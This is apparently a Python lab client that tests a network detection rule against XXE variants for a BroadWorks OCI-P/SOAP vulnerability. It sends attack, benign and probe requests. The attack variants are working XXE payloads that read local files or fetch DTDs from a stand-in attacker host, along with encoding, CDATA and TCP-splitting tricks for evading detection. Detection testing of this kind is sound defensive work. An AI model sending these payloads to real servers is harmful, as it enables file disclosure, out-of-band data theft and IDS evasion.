"""OCI-P / OCI-over-SOAP client for the rule-232 lab (CVE-2026-20320 XXE request variants).

Usage: client.py <host> <attack|benign|probe>          standard library only

Every variant uses its own TCP connection from a fixed client source port, so alerts can be mapped
back to variants (attack: 41000+n, benign: 43000+n, probe: 42000+n; n is the variant's index).
Entity URIs point to *.invalid hosts (RFC 2606) or harmless local files; the mock server never
parses XML, so nothing is resolved. Framing follows broadworks_ocip: XML document + "\n".
"""
import hashlib
import socket
import sys
import time

HOST = sys.argv[1]
MODE = sys.argv[2]
OOB = "http://oob.attacker.invalid"
NS = 'protocol="OCI" xmlns="C" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"'


def doc(sid, cmds, dtd="", enc="ISO-8859-1", decl=True):
    head = f'<?xml version="1.0" encoding="{enc}"?>\n' if decl else ""
    return f'{head}{dtd}<BroadsoftDocument {NS}><sessionId xmlns="">{sid}</sessionId>{cmds}</BroadsoftDocument>'


def auth(user="admin"):
    return f'<command xsi:type="AuthenticationRequest" xmlns=""><userId>{user}</userId></command>'


def login(user="admin", pw="secret", nonce="1700000000000"):
    sig = hashlib.md5(f"{nonce}:{hashlib.sha1(pw.encode()).hexdigest()}".encode()).hexdigest()
    return (f'<command xsi:type="LoginRequest14sp4" xmlns=""><userId>{user}</userId>'
            f'<signedPassword>{sig}</signedPassword></command>')


def cmd(name, body=""):
    return f'<command xsi:type="{name}" xmlns="">{body}</command>'


USER_GET = cmd("UserGetRequest18", "<userId>alice@lab.invalid</userId>")
GROUP_LIST = cmd("GroupGetListInServiceProviderRequest",
                 "<serviceProviderId>SP1</serviceProviderId><responseSizeLimit>100</responseSizeLimit>")
LOGOUT = cmd("LogoutRequest", "<userId>admin</userId>")


def group_add(name, desc="lab group"):
    return cmd("GroupAddRequest", f"<serviceProviderId>SP1</serviceProviderId><groupId>G1</groupId>"
                                  f"<defaultDomain>lab.invalid</defaultDomain><userLimit>10</userLimit>"
                                  f"<groupName>{name}</groupName><callingLineIdName>{desc}</callingLineIdName>")


def esc(s):
    return s.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;").replace('"', "&quot;")


def envelope(op, arg):
    return ('<?xml version="1.0" encoding="UTF-8"?><soapenv:Envelope '
            'xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:xsd="http://www.w3.org/2001/XMLSchema" '
            'xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"><soapenv:Body>'
            f'<ns1:{op} soapenv:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/" '
            f'xmlns:ns1="urn:com:broadsoft:webservice"><in0 xsi:type="xsd:string">{arg}</in0></ns1:{op}>'
            '</soapenv:Body></soapenv:Envelope>')


def http_post(body: bytes, charset="utf-8"):
    return (b"POST /webservice/services/ProvisioningService HTTP/1.1\r\nHost: victim\r\n"
            b"Content-Type: text/xml; charset=" + charset.encode() + b"\r\nSOAPAction: \"\"\r\n"
            b"User-Agent: Axis/1.4\r\nContent-Length: " + str(len(body)).encode() +
            b"\r\nConnection: close\r\n\r\n" + body)


# ---- XXE DTDs (detection strings only; *.invalid hosts) ----
D_SYSTEM = '<!DOCTYPE BroadsoftDocument [<!ENTITY xxe SYSTEM "file:///etc/hostname">]>\n'
D_PUBLIC = f'<!DOCTYPE BroadsoftDocument [<!ENTITY xxe PUBLIC "-//LAB//X" "{OOB}/p.dtd">]>\n'
D_PARAM = f'<!DOCTYPE BroadsoftDocument [<!ENTITY % ext SYSTEM "{OOB}/evil.dtd"> %ext;]>\n'
D_EXTSUB = f'<!DOCTYPE BroadsoftDocument SYSTEM "{OOB}/x.dtd">\n'
D_LOCAL = ('<!DOCTYPE BroadsoftDocument [<!ENTITY % local_dtd SYSTEM '
           '"file:///usr/share/xml/fontconfig/fonts.dtd"><!ENTITY % expr \'aaa)>\'> %local_dtd;]>\n')
D_CHARREF = (f'<!DOCTYPE BroadsoftDocument [<!ENTITY % a "<!ENTITY &#x25; b &#x53;YSTEM \'{OOB}/n\'>">'
             ' %a; %b;]>\n')


def xxe(sid, dtd, enc="ISO-8859-1", user="&xxe;"):
    u = user if "xxe SYSTEM" in dtd or "xxe PUBLIC" in dtd else "admin"
    return doc(sid, auth(u), dtd=dtd, enc=enc)


class Conn:
    def __init__(self, sport, port):
        self.s = socket.socket()
        self.s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        self.s.bind(("", sport))
        self.s.settimeout(3)
        self.s.connect((HOST, port))

    def send(self, data: bytes, pause=0.0):
        self.s.sendall(data)
        if pause:
            time.sleep(pause)

    def recv(self):
        buf = b""
        try:
            while not buf.endswith(b"\n") and b"</html>" not in buf and b"Envelope>" not in buf:
                d = self.s.recv(65535)
                if not d:
                    break
                buf += d
        except socket.timeout:
            pass
        return buf

    def close(self):
        self.s.close()
        time.sleep(0.1)


def oci_once(sport, payload: bytes, port=2208):
    c = Conn(sport, port)
    c.send(payload)
    r = c.recv()
    c.close()
    return r


def soap_once(sport, body: bytes, charset="utf-8"):
    c = Conn(sport, 80)
    c.send(http_post(body, charset))
    r = c.recv()
    c.close()
    return r


def a8_long_prolog(sport, sid):
    full = xxe(sid, D_SYSTEM)
    decl, rest = full.split("\n", 1)
    prolog = decl + "\n<!-- " + ("x" * 3000) + " -->\n"
    c = Conn(sport, 2208)
    c.send(prolog.encode("iso-8859-1"), pause=0.3)       # prolog in its own segments
    c.send((rest + "\n").encode("iso-8859-1"))            # DOCTYPE starts a new segment
    c.recv()
    c.close()


def a8b_second_doc(sport, sid):
    c = Conn(sport, 2208)
    c.send((doc(sid + "-1", auth()) + "\n").encode())
    c.recv()
    c.send((xxe(sid + "-2", D_PARAM) + "\n").encode())
    c.recv()
    c.close()


def a9_split(sport, sid):
    full = (xxe(sid, D_PARAM) + "\n").encode()
    i = full.index(b"<!DOCTYPE") + len(b"<!DOC")
    c = Conn(sport, 2208)
    c.send(full[:i], pause=0.3)                          # "...<!DOC" | "TYPE ..."
    c.send(full[i:])
    c.recv()
    c.close()


def enc_doc(sid, dtd, codec, xml_enc, bom=""):
    return (bom + xxe(sid, dtd, enc=xml_enc) + "\n").encode(codec)


def attack():
    v = [
        ("A1-system", lambda p: oci_once(p, (xxe("A1-system", D_SYSTEM) + "\n").encode())),
        ("A2-public", lambda p: oci_once(p, (xxe("A2-public", D_PUBLIC) + "\n").encode())),
        ("A3-param-oob", lambda p: oci_once(p, (xxe("A3-param-oob", D_PARAM) + "\n").encode())),
        ("A4-ext-subset", lambda p: oci_once(p, (xxe("A4-ext-subset", D_EXTSUB) + "\n").encode())),
        ("A5-local-dtd", lambda p: oci_once(p, (xxe("A5-local-dtd", D_LOCAL) + "\n").encode())),
        ("A6-charref", lambda p: oci_once(p, (xxe("A6-charref", D_CHARREF) + "\n").encode())),
        ("A8-long-prolog", lambda p: a8_long_prolog(p, "A8-long-prolog")),
        ("A8b-second-doc", lambda p: a8b_second_doc(p, "A8b-second-doc")),
        ("A10-utf16le-bom", lambda p: oci_once(p, enc_doc("A10", D_PARAM, "utf-16-le", "UTF-16", "﻿"))),
        ("A11-utf16be-bom", lambda p: oci_once(p, enc_doc("A11", D_PARAM, "utf-16-be", "UTF-16", "﻿"))),
        ("A12le-utf16le", lambda p: oci_once(p, enc_doc("A12le", D_PARAM, "utf-16-le", "UTF-16LE"))),
        ("A12be-utf16be", lambda p: oci_once(p, enc_doc("A12be", D_PARAM, "utf-16-be", "UTF-16BE"))),
        ("A13a-ucs4le", lambda p: oci_once(p, enc_doc("A13a", D_PARAM, "utf-32-le", "UTF-32LE"))),
        ("A13b-ucs4be", lambda p: oci_once(p, enc_doc("A13b", D_PARAM, "utf-32-be", "UTF-32BE"))),
        ("A13c-ebcdic037", lambda p: oci_once(p, enc_doc("A13c", D_PARAM, "cp037", "IBM037"))),
        ("A13d-ebcdic500", lambda p: oci_once(p, enc_doc("A13d", D_PARAM, "cp500", "IBM500"))),
        ("A14-soap-escaped", lambda p: soap_once(p, envelope("processOCIMessage",
                                                              esc(xxe("A14", D_PARAM))).encode())),
        ("A15-soap-cdata", lambda p: soap_once(p, envelope("processOCIMessage",
                                                            "<![CDATA[" + xxe("A15", D_PARAM) + "]]>").encode())),
        ("A16-soap-charref", lambda p: soap_once(p, envelope("processOCIMessage", esc(xxe("A16", D_PARAM))
                                                              .replace("&lt;!DOCTYPE", "&lt;&#33;&#x44;OCTYPE")).encode())),
        ("A17-soap-split-cdata", lambda p: soap_once(p, envelope("processOCIMessage", "<![CDATA[" + xxe("A17", D_PARAM)
                                                                  .replace("<!DOCTYPE", "<!DOC]]><![CDATA[TYPE") + "]]>").encode())),
        ("A18-soap-processMessage", lambda p: soap_once(p, envelope("processMessage",
                                                                     esc(xxe("A18", D_SYSTEM))).encode())),
    ]
    run(v, 41000)


def benign():
    def b1(p):
        c = Conn(p, 2208)
        for d in (doc("B1", auth()), doc("B1", login()), doc("B1", USER_GET), doc("B1", GROUP_LIST),
                  doc("B1", LOGOUT)):
            c.send((d + "\n").encode("iso-8859-1"))
            c.recv()
        c.close()

    def b2(p):
        c = Conn(p, 2208)
        for d in (doc("B2", USER_GET + GROUP_LIST), doc("B2", group_add("Sales"))):
            c.send((d + "\n").encode())
            c.recv()
        c.close()

    v = [
        ("B1-login-flow", b1),
        ("B2-provisioning", b2),
        ("B3-doctype-text-in-values", lambda p: oci_once(p, (doc("B3", group_add(
            "DOCTYPE SYSTEM ENTITY PUBLIC test", "&lt;!DOCTYPE x&gt; &lt;!ENTITY y SYSTEM z&gt;")) + "\n").encode())),
        ("B4a-soap-auth", lambda p: soap_once(p, envelope("processOCIMessage", esc(doc("B4a", auth()))).encode())),
        ("B4b-soap-userget", lambda p: soap_once(p, envelope("processOCIMessage", esc(doc("B4b", USER_GET))).encode())),
        ("B4c-soap-processMessage", lambda p: soap_once(p, envelope("processMessage", esc(doc("B4c", GROUP_LIST))).encode())),
        ("B4d-soap-cdata", lambda p: soap_once(p, envelope("processOCIMessage", "<![CDATA[" + doc("B4d", USER_GET) + "]]>").encode())),
        ("B5a-utf8", lambda p: oci_once(p, (doc("B5a", USER_GET, enc="UTF-8") + "\n").encode())),
        ("B5b-utf16le-bom", lambda p: oci_once(p, ("﻿" + doc("B5b", USER_GET, enc="UTF-16") + "\n").encode("utf-16-le"))),
        ("B5c-utf16be", lambda p: oci_once(p, (doc("B5c", USER_GET, enc="UTF-16BE") + "\n").encode("utf-16-be"))),
        ("B6-html-page", lambda p: http_get(p)),
    ]
    run(v, 43000)


def http_get(p):
    c = Conn(p, 80)
    c.send(b"GET / HTTP/1.1\r\nHost: victim\r\nUser-Agent: curl/8.5.0\r\nConnection: close\r\n\r\n")
    c.recv()
    c.close()


def probe():
    v = [
        ("P1-A1-port2220", lambda p: oci_once(p, (xxe("P1-port2220", D_SYSTEM) + "\n").encode(), port=2220)),
        ("A7-lowercase", lambda p: oci_once(p, (xxe("A7-lower", D_SYSTEM.replace("<!DOCTYPE", "<!doctype")) + "\n").encode())),
        ("A9-split-segments", lambda p: a9_split(p, "A9-split")),
        ("A19-soap-utf16", lambda p: soap_once(p, envelope("processOCIMessage", esc(xxe("A19", D_PARAM)))
                                               .replace('encoding="UTF-8"', 'encoding="UTF-16"').encode("utf-16"), "utf-16")),
        ("A20-dtd-in-envelope", lambda p: soap_once(p, envelope("processOCIMessage", esc(doc("A20", auth()))).replace(
            "?><soapenv:Envelope", f'?><!DOCTYPE soapenv:Envelope [<!ENTITY % s SYSTEM "{OOB}/s.dtd"> %s;]><soapenv:Envelope', 1).encode())),
        ("A21-xinclude", lambda p: oci_once(p, (doc("A21", cmd("UserGetRequest18",
            '<userId><xi:include xmlns:xi="http://www.w3.org/2001/XInclude" parse="text" href="file:///etc/hostname"/></userId>'))
            + "\n").encode())),
        ("B4b-soap-value-doctype-text", lambda p: soap_once(p, envelope("processOCIMessage", esc(doc("B4b-text", group_add(
            esc("<!DOCTYPE html> page title"))))).encode())),
    ]
    run(v, 42000)


def run(variants, base):
    time.sleep(2)  # let tcpdump start
    for n, (name, fn) in enumerate(variants):
        sport = base + n
        fn(sport)
        print(f"{name} sport={sport} sent", flush=True)
        time.sleep(0.2)


if __name__ == "__main__":
    {"attack": attack, "benign": benign, "probe": probe}.get(
        MODE, lambda: sys.exit(f"Error: mode '{MODE}' is not attack, benign or probe."))()
